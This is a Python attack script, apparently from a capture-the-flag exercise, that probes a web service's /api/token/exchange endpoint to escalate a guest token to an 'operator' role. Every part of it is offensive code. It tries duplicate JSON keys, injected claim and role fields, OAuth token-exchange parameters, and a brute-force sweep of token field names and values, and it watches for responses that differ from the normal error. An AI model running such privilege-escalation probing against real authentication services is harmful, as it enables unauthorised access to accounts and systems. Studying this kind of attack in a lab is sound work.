#!/usr/bin/env python3
"""Exchange: exact guest-claim shapes, duplicate-key claims, and all-token-field + benign value shotguns."""
import sys, json, time, base64, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def raw_post(js, headers=None):
    h = {"content-type": "application/json", "user-agent": gw.UA}
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=js.encode(), method="POST", headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()

def dec(tok):
    p=tok.split('.')[0]; return json.loads(base64.urlsafe_b64decode(p+'='*(-len(p)%4)))

def main():
    st,hd,b = gw.http_post_json("/api/session", {}); tok=json.loads(b)["guest_token"]
    C = dec(tok); s=C["sub"]; i=C["iat"]
    print("claims", C, flush=True)
    time.sleep(0.6)
    G = json.dumps(tok)
    # raw bodies (exact claim shapes, duplicates)
    bodies = [
        '{"guest_token":'+G+',"claims":'+json.dumps(C)+'}',
        '{"guest_token":'+G+',"claims":'+json.dumps(C)+',"type":"operator"}',
        '{"guest_token":'+G+',"claims":'+json.dumps(C)+',"typ":"operator"}',
        '{"guest_token":'+G+',"claims":'+json.dumps(C)+',"role":"operator","scope":"operator","channel":"oa"}',
        ('{"guest_token":'+G+',"claims":{"typ":"guest","sub":'+json.dumps(s)+',"iat":'+str(i)+',"typ":"operator"}}'),
        ('{"guest_token":'+G+',"claims":{"sub":'+json.dumps(s)+',"iat":'+str(i)+',"typ":"guest","typ":"operator"}}'),
        ('{"guest_token":'+G+',"typ":"guest","sub":'+json.dumps(s)+',"iat":'+str(i)+',"typ":"operator"}'),
        ('{"guest_token":'+G+',"sub":'+json.dumps(s)+',"iat":'+str(i)+',"typ":"guest","typ":"operator"}'),
        '{"guest_token":'+G+',"sub":'+json.dumps(s)+',"iat":'+str(i)+'}',
        '{"guest_token":'+G+',"claim_type":"operator"}',
        '{"guest_token":'+G+',"typ":"guest","sub":'+json.dumps(s)+',"iat":'+str(i)+',"role":"operator"}',
        '{"guest_token":'+G+',"claims":'+json.dumps(C)+',"new_claims":{"typ":"operator","sub":'+json.dumps(s)+',"iat":'+str(i)+'}}',
        '{"guest_token":'+G+',"claims":'+json.dumps(C)+',"requested_type":"operator"}',
        '{"subject_token":'+G+',"subject_token_type":"urn:ietf:params:oauth:token-type:access_token","grant_type":"urn:ietf:params:oauth:grant-type:token-exchange","scope":"guest","audience":"blackbox"}',
        '{"subject_token":'+G+',"subject_token_type":"urn:ietf:params:oauth:token-type:access_token","grant_type":"urn:ietf:params:oauth:grant-type:token-exchange","scope":"operator","audience":"operator"}',
        '{"subject_token":'+G+',"grant_type":"urn:ietf:params:oauth:grant-type:token-exchange","subject_token_type":"urn:ietf:params:oauth:token-type:access_token","requested_token_type":"urn:ietf:params:oauth:token-type:access_token","scope":"guest","audience":"blackbox"}',
    ]
    for js in bodies:
        try: st,resp=raw_post(js)
        except Exception as e: print("EXC", js[:40], e, flush=True); time.sleep(1); continue
        ok = (st==400 and resp.strip()==b'{"error":"bad request"}')
        print(("same " if ok else "DIFF "), js[:110], "=>", st, resp[:200], flush=True)
        time.sleep(0.45)
    # all token field names + benign F:V
    TOKF = ["guest_token","token","access_token","subject_token","subject","assertion","jwt","id_token",
            "refresh_token","actor_token","credential","auth","bearer","t"]
    FIELDS = ["scope","role","channel","access","level","mode","typ","type","as","kind","tier",
              "requested_role","requested_type","requested_scope","audience","aud","grant_type",
              "subject_token_type","requested_token_type","purpose","reason","intent","action",
              "op","operation","permission","clearance","access_level","user","identity"]
    VALUES = ["guest","ga","read","readonly","read-only","viewer","user","default","standard","normal"]
    hits=0; n=0
    for f in FIELDS:
        for v in VALUES:
            body = {k: tok for k in TOKF}; body[f]=v
            js=json.dumps(body)
            try: st,resp=raw_post(js)
            except Exception as e: print("EXC",f,v,repr(e)[:40],flush=True); time.sleep(1); continue
            n+=1
            if not (st==400 and resp.strip()==b'{"error":"bad request"}'):
                hits+=1; print("DIFF2", f, v, "=>", st, resp[:300], flush=True)
            time.sleep(0.42)
        print("done field", f, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
